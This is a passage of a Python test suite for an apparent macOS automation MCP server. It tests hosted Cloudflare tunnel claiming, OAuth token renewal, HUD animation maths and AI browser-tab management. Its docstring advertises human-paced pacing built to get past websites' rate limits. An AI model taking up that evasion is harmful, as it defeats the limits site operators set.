"""v1.7.0 Release test suite covering built-in hosted Cloudflare domain provisioner, sleep/wake 2s self-healing, 90d sliding OAuth + 15s SSE keepalive, 0Hz/60FPS spring HUD, Option-hover quick controls, MenuBar .app bundler, plus v1.6.0 covering multi-dialogue concurrency, clean dedicated AI browser window, whitelist tab GC, sliding focus lease, snapshot_id ring buffer, plus:
1. Human-Paced Anti-Rate-Limit Same-Origin `fetch_json` (`SameOriginApiPacer`, truncated log-normal pacing, 3s GET dedup cache, `429/Retry-After` circuit breaker, strict same-origin exfiltration lock, and redundant post-snapshot skip);
2. `el.checkVisibility()` Fast Walk + Same-URL Incremental DOM Diff (`compute_dom_snapshot_diff` & `BrowserManager.format_snapshot_output`);
3. Zero-PNG `CGImage` Vision OCR + Compact `ocr_text_digest` Default Layering + `0ms` Local OCR Hot Cache for `assert_text`/`forbid_text`/`click_text`;
4. Safari Single-Transaction JXA Action + Post-Snapshot Batching (`execute_actions_batch`) + Built-in Parameterized Safe Fast Macros (`im_safe_send`, `feishu_safe_jump`, `web_api_get`);
5. 2-Second Running App PID Cache, Focused `AXValue` Zero-Clipboard Direct Write, Lightweight Pasteboard Derived-TIFF Filtering (`filter_pasteboard_item_types`), and `wait_for_text` Fast Condition Polling;
Plus all v1.4.1 / v1.4.0 / v1.3.0 / v1.2.x / Round-1/2/3 security, anti-hallucination, privacy, and micro-interaction regressions.
"""

from __future__ import annotations

import asyncio
import io
import json
import os
import random
import re
import subprocess
import sys
import tempfile
import threading
import time
import types
import unittest
from pathlib import Path
from unittest import mock

import numpy as np
from PIL import Image as PILImage

from mac_hybrid_mcp import __version__
from mac_hybrid_mcp.app_bridge import (
    BUILTIN_SKILLS_DIR,
    ProAppBridge,
    validate_osa_script_safety,
)
from mac_hybrid_mcp.browser import (
    BrowserManager,
    CDPPlaywrightBackend,
    ManagedTabRegistry,
    SafariJXABackend,
    SameOriginApiPacer,
    build_chrome_ai_tab_group_jxa,
    build_dom_snapshot_js,
    build_safari_dedicated_new_tab_jxa,
    _DOM_SNAPSHOT_JS,
    _FIND_DEEP_ELEMENT_JS_FN,
    compute_dom_snapshot_diff,
    discover_local_chromium_cdp_ws,
    sample_human_api_interval_sec,
    validate_safe_browser_url,
    validate_same_origin_fetch_url,
)
from mac_hybrid_mcp.cli import (
    build_launch_agent_plist_dict,
    generate_domestic_remote_mcp_config,
    prompt_macos_tcc_permissions,
    remove_env_key,
    upsert_env_secret,
)
from mac_hybrid_mcp.config import AppConfig, DEFAULT_PROVISIONER_URL, resolve_default_state_dir
from mac_hybrid_mcp.macos_app import DEFAULT_APP_BUNDLE_ID, build_macos_menu_app_bundle
from mac_hybrid_mcp.fast_json import AuditLogger, fast_loads
from mac_hybrid_mcp.files import SandboxedFileManager
from mac_hybrid_mcp.macos import (
    FAIL_CLOSED_GROUNDING_CONTRACT,
    HudController,
    HudVisualState,
    MacGUIEngine,
    apply_privacy_mask_numpy,
    build_hud_payload,
    build_ocr_text_digest,
    compute_capsule_dodge_alpha,
    compute_notch_safe_capsule_y,
    compute_optimal_hud_tick_interval_sec,
    resolve_aura_semantic_rgb,
    step_critically_damped_spring,
    compute_focus_crop_region,
    compute_union_display_bounds,
    compute_vision_downscale,
    filter_pasteboard_item_types,
    project_image_pixel_to_logical,
    sanitize_hud_copy,
    select_screen_index_for_quartz_point,
)
from mac_hybrid_mcp.macos.input import resolve_hotkey_codes_and_shift
from mac_hybrid_mcp.network import (
    ManagedTunnelProcess,
    TunnelOrchestrator,
    claim_hosted_cloudflare_tunnel,
    count_leading_zero_bits,
    solve_sha256_pow,
    detect_sleep_wake_clock_jump,
    prepare_named_cloudflare_command_and_env,
    prepare_ngrok_command_and_env,
    release_hosted_cloudflare_tunnel,
)
from mac_hybrid_mcp.pipeline import BUILTIN_ACTION_MACROS, HybridPipelineRunner, resolve_templates
from mac_hybrid_mcp.presence import (
    CG_EVENT_TAP_DISABLED_BY_TIMEOUT,
    CG_FLAG_MASK_ALTERNATE,
    CG_FLAG_MASK_COMMAND,
    CG_FLAG_MASK_CONTROL,
    CG_FLAG_MASK_SHIFT,
    SPACE_VIRTUAL_KEYCODE,
    ExecutionMode,
    PresenceCoordinator,
    handle_cg_event_tap_event,
    is_toggle_pause_hotkey_event,
)
from mac_hybrid_mcp.security import SecurityGateway, SecurityViolationError
from mac_hybrid_mcp.session_mux import (
    CURRENT_SESSION_ID,
    SessionNamespaceASGI,
    bind_session_id,
    derive_session_id_from_http_scope,
    resolve_dom_ref_attr,
    resolve_namespaced_tab_id,
)


def _install_mock_mcp_modules(use_v1_fastmcp_only: bool = False) -> None:
    for k in list(sys.modules.keys()):
        if k.startswith("mcp") or k in ("mac_hybrid_mcp.auth", "mac_hybrid_mcp.server"):
            sys.modules.pop(k, None)

    base_mods = [
        "mcp",
        "mcp.types",
        "mcp.server",
        "mcp.server.transport_security",
        "mcp.server.auth",
        "mcp.server.auth.provider",
        "mcp.server.auth.settings",
        "mcp.shared",
        "mcp.shared.auth",
        "pydantic",
        "starlette",
        "starlette.middleware",
        "starlette.middleware.gzip",
        "starlette.requests",
        "starlette.responses",
    ]
    for mod_name in base_mods:
        if mod_name not in sys.modules:
            sys.modules[mod_name] = types.ModuleType(mod_name)

    class DummyModel:
        def __init__(self, *args, **kw):
            if args:
                self.payload = args[0]
            for k, v in kw.items():
                setattr(self, k, v)

    class RegistrationError(Exception):
        def __init__(self, error="", error_description=""):
            super().__init__(error_description or error)

    class DummyRoute:
        def __init__(self, path: str):
            self.path = path

    class DummyASGIApp:
        def __init__(self, paths: list[str]):
            self.routes = [DummyRoute(p) for p in paths]
            self.router = types.SimpleNamespace(routes=self.routes)

        async def __call__(self, scope, receive, send):
            pass

    sys.modules["pydantic"].AnyHttpUrl = str
    sys.modules["pydantic"].AnyUrl = str
    sys.modules["mcp.types"].ToolAnnotations = DummyModel
    sys.modules["mcp.server.transport_security"].TransportSecuritySettings = DummyModel

    for cls_name in ["AccessToken", "AuthorizationCode", "AuthorizationParams", "RefreshToken"]:
        setattr(sys.modules["mcp.server.auth.provider"], cls_name, DummyModel)
    sys.modules["mcp.server.auth.provider"].RegistrationError = RegistrationError
    sys.modules["mcp.server.auth.provider"].OAuthAuthorizationServerProvider = object
    sys.modules["mcp.server.auth.provider"].construct_redirect_uri = lambda base, **kw: base

    for cls_name in ["AuthSettings", "ClientRegistrationOptions", "RevocationOptions"]:
        setattr(sys.modules["mcp.server.auth.settings"], cls_name, DummyModel)

    sys.modules["mcp.shared.auth"].OAuthClientInformationFull = DummyModel
    sys.modules["mcp.shared.auth"].OAuthToken = DummyModel

    class DummyGZip:
        def __init__(self, app, minimum_size=1024):
            self.app = app

        async def __call__(self, scope, receive, send):
            await self.app(scope, receive, send)

    sys.modules["starlette.middleware.gzip"].GZipMiddleware = DummyGZip
    sys.modules["starlette.requests"].Request = object
    for r_cls in ["HTMLResponse", "JSONResponse", "RedirectResponse"]:
        setattr(sys.modules["starlette.responses"], r_cls, DummyModel)

    class DummyServerCls:
        def __init__(self, name: str, **kw):
            self.name = name
            self.registered_tools = []
            self.registered_resources = []
            self.registered_routes = []

        def tool(self, *a, **kw):
            def wrap(fn):
                self.registered_tools.append((fn.__name__, kw, fn))
                return fn

            return wrap

        def resource(self, uri, *a, **kw):
            def wrap(fn):
                self.registered_resources.append((uri, fn.__name__))
                return fn

            return wrap

        def custom_route(self, path, *a, **kw):
            def wrap(fn):
                self.registered_routes.append((path, fn.__name__, fn))
                return fn

            return wrap

        def streamable_http_app(self, **kw):
            return DummyASGIApp(["/mcp", "/login", "/health"])

        def sse_app(self, **kw):
            return DummyASGIApp(["/sse", "/messages/"])

    if use_v1_fastmcp_only:
        mod_v1 = types.ModuleType("mcp.server.fastmcp")
        mod_v1.FastMCP = DummyServerCls
        mod_v1.Image = DummyModel
        sys.modules["mcp.server.fastmcp"] = mod_v1
    else:
        mod_v2 = types.ModuleType("mcp.server.mcpserver")
        mod_v2.MCPServer = DummyServerCls
        mod_v2.Image = DummyModel
        sys.modules["mcp.server.mcpserver"] = mod_v2


class TestMacHybridMCPv170(unittest.TestCase):
    def setUp(self):
        self._saved_sys_modules = dict(sys.modules)

    def tearDown(self):
        for k in list(sys.modules.keys()):
            if k not in self._saved_sys_modules and (
                k.startswith(("mcp", "pydantic", "starlette"))
                or k in ("mac_hybrid_mcp.auth", "mac_hybrid_mcp.server")
            ):
                sys.modules.pop(k, None)
        for k, v in self._saved_sys_modules.items():
            if k.startswith(("mcp", "pydantic", "starlette")) or k in ("mac_hybrid_mcp.auth", "mac_hybrid_mcp.server"):
                sys.modules[k] = v

    def test_release_version_and_builtin_provisioner_url(self):
        self.assertEqual(__version__, "1.2.2")
        self.assertEqual(DEFAULT_PROVISIONER_URL, "https://mcp-claim.drag0ndddd.com")
        worker_js = (Path(__file__).resolve().parents[1] / "deploy" / "cloudflare-provisioner-worker.js")
        self.assertTrue(worker_js.is_file())
        w_txt = worker_js.read_text(encoding="utf-8")
        self.assertIn("/v1/claim", w_txt)
        self.assertIn("/v1/release", w_txt)
        self.assertIn("constantTimeMatch", w_txt)

    def test_v171_zero_invite_pow_auto_claim_and_auto_provider_graceful_fallback(self):
        """Verify v1.7.1 out-of-the-box zero-invite PoW auto-claim (GET /v1/challenge + SHA-256 PoW) and auto fallback."""
        import hashlib

        chal = "1700000000000.12.aabbccddeeff.12345678.deadbeef"
        nonce = solve_sha256_pow(chal, difficulty_bits=12)
        digest = hashlib.sha256(f"{chal}:{nonce}".encode("utf-8")).digest()
        self.assertGreaterEqual(count_leading_zero_bits(digest), 12)

        seen_claim_body = {}

        def _fake_get_challenge(url, hdrs, timeout):
            self.assertTrue(url.endswith("/v1/challenge"))
            return 200, json.dumps({"ok": True, "challenge": chal, "difficulty": 12})

        def _fake_post_pow_claim(url, hdrs, body, timeout):
            doc = json.loads(body.decode("utf-8"))
            seen_claim_body.update(doc)
            d = hashlib.sha256(f"{doc['pow_challenge']}:{doc['pow_nonce']}".encode("utf-8")).digest()
            self.assertGreaterEqual(count_leading_zero_bits(d), 12)
            return 200, json.dumps(
                {
                    "ok": True,
                    "hostname": "mcp-99887766.drag0ndddd.com",
                    "public_url": "https://mcp-99887766.drag0ndddd.com",
                    "tunnel_id": "tun-pow-001",
                    "tunnel_token": "cf_pow_auto_token_xyz",
                }
            )

        claimed = claim_hosted_cloudflare_tunnel(
            invite_code="",
            http_get_fn=_fake_get_challenge,
            http_post_fn=_fake_post_pow_claim,
        )
        self.assertEqual(claimed["public_url"], "https://mcp-99887766.drag0ndddd.com")
        self.assertEqual(seen_claim_body["invite_code"], "")
        self.assertEqual(seen_claim_body["pow_challenge"], chal)

        # Verify `auto` defaults to `hosted` out-of-the-box when cloudflared is installed, and gracefully falls back to `quick` if claim fails
        orch = TunnelOrchestrator(local_host="127.0.0.1", local_port=8765)
        with mock.patch("shutil.which", side_effect=lambda b: "/opt/homebrew/bin/cloudflared" if b == "cloudflared" else None):
            self.assertEqual(orch.resolve_auto_provider(), "hosted")

        fake_quick = ManagedTunnelProcess("quick", "https://fallback-demo.trycloudflare.com", None)
        with (
            mock.patch("shutil.which", side_effect=lambda b: "/opt/homebrew/bin/cloudflared" if b == "cloudflared" else None),
            mock.patch("mac_hybrid_mcp.network.diagnose_network"),
            mock.patch.object(orch, "get_tailscale_https_domain", return_value=""),
            mock.patch("mac_hybrid_mcp.network.claim_hosted_cloudflare_tunnel", side_effect=RuntimeError("offline")),
            mock.patch.object(orch, "_start_quick_tunnel", return_value=fake_quick) as m_quick,
        ):
            mt_fb, _ = orch.start(provider="auto")
            self.assertEqual(mt_fb.provider, "quick")
            self.assertEqual(m_quick.call_count, 1)

    def test_v170_hosted_cloudflare_provisioner_claim_persist_reuse_and_release(self):
        """Verify Scheme-A built-in provisioner claim (401 invite check + 200 claim), zero-wait .env reuse, and release."""
        def _fake_post_401(url, hdrs, body, timeout):
            return 401, json.dumps({"ok": False, "error": "invalid_invite_code", "message": "Invalid invite"})

        with self.assertRaises(PermissionError):
            claim_hosted_cloudflare_tunnel(invite_code="", http_post_fn=_fake_post_401)

        captured_calls = []

        def _fake_post_200(url, hdrs, body, timeout):
            captured_calls.append((url, dict(hdrs), json.loads(body.decode("utf-8"))))
            if url.endswith("/v1/claim"):
                return 200, json.dumps(
                    {
                        "ok": True,
                        "hostname": "mcp-a1b2c3d4.drag0ndddd.com",
                        "public_url": "https://mcp-a1b2c3d4.drag0ndddd.com",
                        "tunnel_id": "tun-uuid-001",
                        "tunnel_token": "cf_single_tunnel_token_demo_12345",
                    }
                )
            return 200, json.dumps({"ok": True, "tunnel_id": "tun-uuid-001", "removed_dns_records": 1})

        claimed = claim_hosted_cloudflare_tunnel(
            invite_code="MCP-TEST-INVITE",
            local_port=8765,
            http_post_fn=_fake_post_200,
        )
        self.assertEqual(claimed["public_url"], "https://mcp-a1b2c3d4.drag0ndddd.com")
        self.assertEqual(claimed["tunnel_token"], "cf_single_tunnel_token_demo_12345")
        self.assertEqual(captured_calls[0][1].get("X-Invite-Code"), "MCP-TEST-INVITE")

        with tempfile.TemporaryDirectory() as td:
            env_f = Path(td) / ".env"
            orch = TunnelOrchestrator(local_host="127.0.0.1", local_port=8765)
            persisted = {}

            def _on_claimed(pub_u: str, tok: str) -> None:
                persisted["url"] = pub_u
                persisted["tok"] = tok
                upsert_env_secret(env_f, "MCP_PUBLIC_URL", pub_u)
                upsert_env_secret(env_f, "MCP_CF_TUNNEL_TOKEN", tok)

            fake_managed = ManagedTunnelProcess("cloudflare", "https://mcp-a1b2c3d4.drag0ndddd.com", None)
            with (
                mock.patch("mac_hybrid_mcp.network.diagnose_network"),
                mock.patch("mac_hybrid_mcp.network.claim_hosted_cloudflare_tunnel", return_value=claimed) as m_claim,
                mock.patch.object(orch, "_start_named_cloudflare", return_value=fake_managed) as m_named,
            ):
                mt1, _ = orch.start(provider="hosted", invite_code="MCP-TEST-INVITE", on_credentials_claimed=_on_claimed)
                self.assertEqual(mt1.public_url, "https://mcp-a1b2c3d4.drag0ndddd.com")
                self.assertEqual(m_claim.call_count, 1)
                self.assertEqual(m_named.call_count, 1)

                # Second startup with persisted .env credentials MUST reuse directly with 0 provisioner HTTP calls!
                mt2, _ = orch.start(
                    provider="hosted",
                    configured_public_url=persisted["url"],
                    cf_token=persisted["tok"],
                )
                self.assertEqual(mt2.public_url, "https://mcp-a1b2c3d4.drag0ndddd.com")
                self.assertEqual(m_claim.call_count, 1)

            rel = release_hosted_cloudflare_tunnel("cf_single_tunnel_token_demo_12345", http_post_fn=_fake_post_200)
            self.assertTrue(rel["ok"])
            remove_env_key(env_f, "MCP_CF_TUNNEL_TOKEN")
            self.assertNotIn("MCP_CF_TUNNEL_TOKEN", env_f.read_text(encoding="utf-8"))

    def test_v170_sleep_wake_2s_fast_self_heal_and_refcounted_idle_sleep_guard(self):
        """Verify conn-1: Mac sleep/wake clock-jump detection, single-probe instant tunnel hot-heal, and prevent_idle_sleep_scope."""
        self.assertFalse(detect_sleep_wake_clock_jump(wall_elapsed_sec=8.4, expected_interval_sec=8.0))
        self.assertTrue(detect_sleep_wake_clock_jump(wall_elapsed_sec=45.0, expected_interval_sec=8.0))

        probe_map = {
            "http://127.0.0.1:8765/health": True,
            "https://mcp-demo.drag0ndddd.com/health": False,
        }
        managed = ManagedTunnelProcess(
            "cloudflare",
            "https://mcp-demo.drag0ndddd.com",
            None,
            restart_cmd=[sys.executable, "-c", "import time; time.sleep(5)"],
            restart_env=dict(os.environ),
            check_interval_sec=10.0,
            local_health_url="http://127.0.0.1:8765/health",
            max_blackhole_failures=3,
            probe_fn=lambda url, _t: probe_map.get(url, False),
        )
        try:
            with mock.patch.object(managed, "_spawn_replacement_locked", return_value=True) as m_spawn:
                # Normal periodic probe requires 3 consecutive failures, so 1 failure only returns probe_failed:
                self.assertEqual(managed.evaluate_end_to_end_health(single_failure_heal=False), "probe_failed")
                self.assertEqual(m_spawn.call_count, 0)

                # System wake triggers immediate single-failure hot-restart (<2s recovery)!
                managed.consecutive_probe_failures = 0
                outcome = managed.notify_system_wake(immediate_probe=True)
                self.assertEqual(outcome, "healed_on_wake")
                self.assertEqual(managed.wake_heal_count, 1)
                self.assertEqual(m_spawn.call_count, 1)
        finally:
            managed.stop()

        pres = PresenceCoordinator()
        self.assertFalse(pres.is_idle_sleep_prevented())
        with pres.prevent_idle_sleep_scope():
            self.assertTrue(pres.is_idle_sleep_prevented())
            with pres.prevent_idle_sleep_scope():
                self.assertTrue(pres.is_idle_sleep_prevented())
            self.assertTrue(pres.is_idle_sleep_prevented())
        self.assertFalse(pres.is_idle_sleep_prevented())

    def test_v170_oauth_90d_sliding_renewal_and_15s_sse_keepalive_heartbeat(self):
        """Verify conn-2: 7d AccessToken + 90d sliding RefreshToken auto-extension & /sse ASGI `: keepalive` heartbeat."""
        _install_mock_mcp_modules(use_v1_fastmcp_only=False)
        import mac_hybrid_mcp.auth as auth_mod
        import mac_hybrid_mcp.server as srv_mod

        fake_now = [1_700_000_000.0]
        with tempfile.TemporaryDirectory() as td:
            with mock.patch.dict(os.environ, {"MCP_TRANSPORT": "http", "MCP_HUD": "false"}, clear=False):
                cfg = AppConfig.load(Path(td))
            self.assertEqual(cfg.oauth_access_ttl_sec, 7 * 24 * 3600)
            self.assertEqual(cfg.oauth_refresh_ttl_sec, 90 * 24 * 3600)

            provider = auth_mod.MultiClientOAuthProvider(cfg, clock_fn=lambda: fake_now[0])
            client_obj = types.SimpleNamespace(client_id="gemini-web-client", client_name="Google Gemini")
            issued_tok = provider._issue_tokens_locked(client_obj, ["mcp"])
            at_str = issued_tok.access_token
            rt_str = issued_tok.refresh_token
            initial_at_exp = provider.access_tokens[at_str].expires_at
            initial_rt_exp = provider.refresh_tokens[rt_str].expires_at

            # Advance 4.5 days (> half of 7d access TTL): active tool call must sliding-extend both Access & Refresh tokens!
            fake_now[0] += 4.5 * 24 * 3600
            loaded_at = asyncio.run(provider.load_access_token(at_str))
            self.assertIsNotNone(loaded_at)
            self.assertGreater(provider.access_tokens[at_str].expires_at, initial_at_exp + int(4 * 24 * 3600))
            self.assertGreater(provider.refresh_tokens[rt_str].expires_at, initial_rt_exp + int(4 * 24 * 3600))

            # Passcode paste auto-trim verification
            req_url = asyncio.run(
                provider.authorize(
                    client_obj,
                    types.SimpleNamespace(
                        scopes=["mcp"],
                        code_challenge="ch",
                        redirect_uri="https://gemini.google.com/oauth/callback",
                        redirect_uri_provided_explicitly=True,
                        state="st1",
                    ),
                )
            )
            req_id = req_url.split("request=")[1]
            reason, _ = provider.verify_and_issue_code(req_id, f"  {cfg.passcode}\n ")
            self.assertEqual(reason, "ok")

            pin_html = auth_mod.render_login_page("req_1", require_pin=True, client_label="Google Gemini")
            self.assertIn('id="pin-grid"', pin_html)
            self.assertEqual(pin_html.count('class="pin-cell"'), 6)

        # Verify SelectiveGZipASGI injects `: keepalive\n\n` on idle /sse stream while keeping .raw_app intact
        async def _slow_sse_endpoint(scope, receive, send):
            await send(
                {
                    "type": "http.response.start",
                    "status": 200,
                    "headers": [(b"content-type", b"text/event-stream; charset=utf-8")],
                }
            )
            await send({"type": "http.response.body", "body": b"event: endpoint\ndata: /messages\n\n", "more_body": True})
            await asyncio.sleep(0.14)
            await send({"type": "http.response.body", "body": b"", "more_body": False})

        sse_wrapper = srv_mod.SelectiveGZipASGI(_slow_sse_endpoint, sse_keepalive_sec=0.04)
        self.assertIs(sse_wrapper.raw_app, _slow_sse_endpoint)
        emitted_chunks: list[bytes] = []

        async def _collect_sse():
            async def _send(msg):
                if msg.get("type") == "http.response.body":
                    emitted_chunks.append(msg.get("body", b""))

            await sse_wrapper({"type": "http", "path": "/sse", "headers": []}, None, _send)

        asyncio.run(_collect_sse())
        self.assertTrue(any(b": keepalive\n\n" in c for c in emitted_chunks))

    def test_v170_0hz_idle_60fps_critically_damped_spring_semantic_aura_and_option_hover(self):
        """Verify ux-1/2/3: 0Hz idle timer sleep, 60FPS critically-damped spring (zero overshoot), 3-color semantic aura, notch-safe Y, and Option-hover."""
        # 1) Critically damped spring converges smoothly to 1.0 with zero overshoot (> 1.0)
        pos, vel = 0.0, 0.0
        max_seen = 0.0
        for _ in range(30):
            pos, vel = step_critically_damped_spring(pos, vel, target=1.0, dt=1.0 / 60.0, omega=22.0)
            max_seen = max(max_seen, pos)
        self.assertLessEqual(max_seen, 1.0001)
        self.assertAlmostEqual(pos, 1.0, places=3)
        self.assertAlmostEqual(vel, 0.0, places=2)

        # 2) Adaptive tick scheduler returns None (0Hz) when idle/hidden, 1/60s in motion, 1/24s steady
        self.assertIsNone(
            compute_optimal_hud_tick_interval_sec(
                want_visible=False,
                aura_alpha=0.0,
                capsule_alpha=0.0,
                spring_in_motion=False,
                ripple_active=False,
            )
        )
        self.assertAlmostEqual(
            compute_optimal_hud_tick_interval_sec(False, 0.0, 0.5, spring_in_motion=True, ripple_active=False) or 0.0,
            1.0 / 60.0,
            places=4,
        )
        self.assertAlmostEqual(
            compute_optimal_hud_tick_interval_sec(True, 0.8, 1.0, spring_in_motion=False, ripple_active=False) or 0.0,
            1.0 / 60.0,
            places=4,
        )
        self.assertAlmostEqual(
            compute_optimal_hud_tick_interval_sec(True, 0.0, 1.0, spring_in_motion=False, ripple_active=False) or 0.0,
            1.0 / 30.0,
            places=4,
        )
        self.assertIsNone(
            compute_optimal_hud_tick_interval_sec(True, 0.0, 1.0, spring_in_motion=False, ripple_active=False, manual_paused=True)
        )

        # 3) Three semantic aura palettes & Handoff soft amber glow
        self.assertEqual(resolve_aura_semantic_rgb("exclusive"), (0.24, 0.58, 1.00))
        self.assertEqual(resolve_aura_semantic_rgb("handoff"), (0.96, 0.66, 0.16))
        self.assertEqual(resolve_aura_semantic_rgb("background"), (0.20, 0.81, 0.58))
        p_handoff = build_hud_payload(HudVisualState.HANDOFF, custom_title="请完成验证")
        self.assertTrue(p_handoff["aura"])
        self.assertAlmostEqual(p_handoff["aura_scale"], 0.55, places=2)
        self.assertEqual(p_handoff["aura_rgb"], [0.96, 0.66, 0.16])

        # 4) Notch-safe Y offset (38pt notch screen leaves 14pt margin below visibleFrame top; standard 24pt screen leaves 10pt)
        y_notch = compute_notch_safe_capsule_y(0.0, 982.0, 0.0, 944.0, capsule_height=34.0)
        y_std = compute_notch_safe_capsule_y(0.0, 1080.0, 0.0, 1056.0, capsule_height=34.0)
        self.assertEqual(y_notch, 944.0 - 34.0 - 14.0)
        self.assertEqual(y_std, 1056.0 - 34.0 - 10.0)

        # 5) Holding Option while hovering capsule solidifies alpha to 1.0 instead of ghost-dodging to 0.18
        cap_rect = (420.0, 850.0, 200.0, 34.0)
        self.assertAlmostEqual(compute_capsule_dodge_alpha((500.0, 865.0), cap_rect, interactive=False, option_pressed=False), 0.18, places=3)
        self.assertEqual(compute_capsule_dodge_alpha((500.0, 865.0), cap_rect, interactive=False, option_pressed=True), 1.0)

    def test_v170_hud_worker_crash_respawn_menubar_controls_and_native_app_bundle_builder(self):
        """Verify conn-3 + build-app: HUD worker crash auto-respawn, dynamic URL sync, MenuBar callbacks, and MacHybridMCP.app bundle."""
        cleaned_tabs = []
        reconnected = []
        hud = HudController(
            enabled=True,
            public_url="https://old.trycloudflare.com",
            tunnel_provider="quick",
            on_cleanup_ai_tabs=lambda: cleaned_tabs.append(True),
            on_reconnect_tunnel=lambda: reconnected.append(True),
            managed_tabs_count_fn=lambda: 3,
        )
        try:
            payload = hud.show_background("Safari")
            self.assertEqual(payload["managed_ai_tabs"], 3)
            self.assertEqual(payload["tunnel_provider"], "quick")

            hud.handle_worker_event("cleanup_ai_tabs")
            hud.handle_worker_event("reconnect_tunnel")
            self.assertEqual(cleaned_tabs, [True])
            self.assertEqual(reconnected, [True])

            hud.set_public_url("https://new-url.trycloudflare.com")
            self.assertEqual(hud.last_payload["public_url"], "https://new-url.trycloudflare.com")

            # Simulate dead worker process & verify auto-respawn increments worker_respawn_count
            dead_proc = mock.MagicMock()
            dead_proc.poll.return_value = 1
            live_proc = mock.MagicMock()
            live_proc.poll.return_value = None
            live_proc.stdin = io.StringIO()
            live_proc.stdout = io.StringIO("")
            hud._proc = dead_proc
            hud._last_spawn_attempt_mono = -10.0
            with mock.patch("subprocess.Popen", return_value=live_proc):
                self.assertTrue(hud._ensure_worker_locked(platform_override="darwin"))
                self.assertEqual(hud.worker_respawn_count, 1)
        finally:
            hud.shutdown()

        # Verify MacHybridMCP.app bundle generation
        with tempfile.TemporaryDirectory() as td:
            tp = Path(td)
            out_apps = tp / "Applications"
            st_dir = tp / "state"
            st_dir.mkdir()
            app_info = build_macos_menu_app_bundle(
                output_dir=out_apps,
                state_dir=st_dir,
                tunnel_mode="hosted",
                ad_hoc_sign=False,
            )
            self.assertTrue(app_info["ok"])
            self.assertEqual(app_info["bundle_id"], DEFAULT_APP_BUNDLE_ID)
            self.assertTrue(app_info["ls_ui_element"])
            plist_p = Path(app_info["info_plist_path"])
            exec_p = Path(app_info["executable_path"])
            self.assertTrue(plist_p.is_file())
            self.assertTrue(exec_p.is_file())
            self.assertTrue(os.access(exec_p, os.X_OK))
            self.assertIn("--tunnel hosted", exec_p.read_text(encoding="utf-8"))

    def test_v160_safari_and_cdp_dedicated_ai_background_window_keeps_user_window_clean(self):
        """Verify mux-1: dedicated background AI workspace window JXA/CDP keeps user windows[0] untouched and passes lexical JXA sandbox."""
        sec = SecurityGateway(profile="standard")
        jxa_first = build_safari_dedicated_new_tab_jxa("https://developer.apple.com/documentation", ai_workspace_win_id=None, dedicated_window=True)
        self.assertIn("safari.documents.push(doc)", jxa_first)
        self.assertIn("userFrontWin.index = 1", jxa_first)
        validate_osa_script_safety(jxa_first, "Safari", sec)

        jxa_chrome = build_chrome_ai_tab_group_jxa("https://developer.apple.com/documentation", group_title="AI 协作")
        self.assertIn("userWin.index = 1", jxa_chrome)
        validate_osa_script_safety(jxa_chrome, "Google Chrome", sec)

        safari = SafariJXABackend(dedicated_ai_window=True)
        captured_wrappers: list[str] = []

        def _fake_exec_jxa(wrapper: str):
            captured_wrappers.append(wrapper)
            if len(captured_wrappers) == 1:
                return {
                    "ok": True,
                    "win_id": 702,
                    "ai_workspace_win_id": 702,
                    "created_dedicated_window": True,
                    "win_index": 1,
                    "tab_index": 0,
                    "url": "https://developer.apple.com/documentation",
                    "title": "Apple Developer",
                }
            return {
                "ok": True,
                "win_id": 702,
                "ai_workspace_win_id": 702,
                "created_dedicated_window": False,
                "win_index": 1,
                "tab_index": 1,
                "url": "https://example.com/second",
                "title": "Second AI Tab",
            }

        with mock.patch.object(safari, "_exec_jxa", side_effect=_fake_exec_jxa):
            r1 = safari.execute_action({"type": "new_tab", "url": "https://developer.apple.com/documentation"}, tab_id="chat_a:default", session_id="chat_a")
            self.assertTrue(r1["ok"])
            self.assertTrue(r1["dedicated_ai_window"])
            self.assertEqual(safari._ai_workspace_win_id, 702)
            self.assertIn("const knownAiWinId = null;", captured_wrappers[0])

            r2 = safari.execute_action({"type": "new_tab", "url": "https://example.com/second"}, tab_id="chat_b:default", session_id="chat_b")
            self.assertTrue(r2["ok"])
            self.assertIn("const knownAiWinId = 702;", captured_wrappers[1])
            self.assertEqual(safari.tab_registry.summary()["managed_count"], 2)

    def test_v160_managed_tab_registry_whitelist_protects_user_tabs_and_lru_ttl_gc(self):
        """Verify mux-2: permanent whitelist for pre-existing user tabs, LRU quota eviction, idle TTL auto-GC, and session-scoped cleanup_ai_tabs."""
        virt_clock = {"t": 100.0}
        reg = ManagedTabRegistry(max_managed_tabs=2, idle_ttl_sec=60.0, clock_fn=lambda: virt_clock["t"])

        # Permanently protect user's pre-existing email tab
        reg.protect_user_tab("safari", "100:https://mail.example.com")
        self.assertTrue(reg.is_user_protected("safari", "100:https://mail.example.com"))
        self.assertEqual(reg.register_ai_tab("safari", "user_slot", "chat_a", native_identity="100:https://mail.example.com"), [])
        self.assertEqual(reg.summary()["managed_count"], 0)

        # Register 3 AI tabs -> oldest AI tab (chat_a:t1) auto-evicts via LRU when max_managed_tabs=2
        self.assertEqual(reg.register_ai_tab("safari", "chat_a:t1", "chat_a", native_identity="win702:https://a1.example.com"), [])
        virt_clock["t"] = 110.0
        self.assertEqual(reg.register_ai_tab("safari", "chat_a:t2", "chat_a", native_identity="win702:https://a2.example.com"), [])
        virt_clock["t"] = 120.0
        ev_lru = reg.register_ai_tab("safari", "chat_b:t3", "chat_b", native_identity="win702:https://b3.example.com")
        self.assertEqual(len(ev_lru), 1)
        self.assertEqual(ev_lru[0]["slot_tab_id"], "chat_a:t1")
        self.assertEqual(ev_lru[0]["evict_reason"], "max_ai_tabs_lru")

        # Advance past 60s idle TTL -> chat_a:t2 auto-evicts on touch of chat_b:t3
        virt_clock["t"] = 185.0
        ev_ttl = reg.touch("safari", "chat_b:t3")
        self.assertEqual(len(ev_ttl), 1)
        self.assertEqual(ev_ttl[0]["slot_tab_id"], "chat_a:t2")
        self.assertEqual(ev_ttl[0]["evict_reason"], "idle_ttl_expired")

        # Verify Safari close_tab refuses to close user-whitelisted tab, while cleanup_ai_tabs only closes target session's AI tabs
        safari = SafariJXABackend(tab_registry=reg, dedicated_ai_window=True)
        safari._bound_tabs["user_mail"] = {"win_id": 100, "url": "https://mail.example.com"}
        safari._bound_tabs["chat_b:t3"] = {"win_id": 702, "tab_index": 0, "url": "https://b3.example.com", "ai_managed": True}
        reg.register_ai_tab("safari", "chat_a:t4", "chat_a", native_identity="win702:https://a4.example.com", meta={"win_id": 702, "url": "https://a4.example.com"})
        safari._bound_tabs["chat_a:t4"] = {"win_id": 702, "tab_index": 1, "url": "https://a4.example.com", "ai_managed": True}

        with mock.patch.object(safari, "_exec_jxa", return_value={"closed": True}) as jxa_mock:
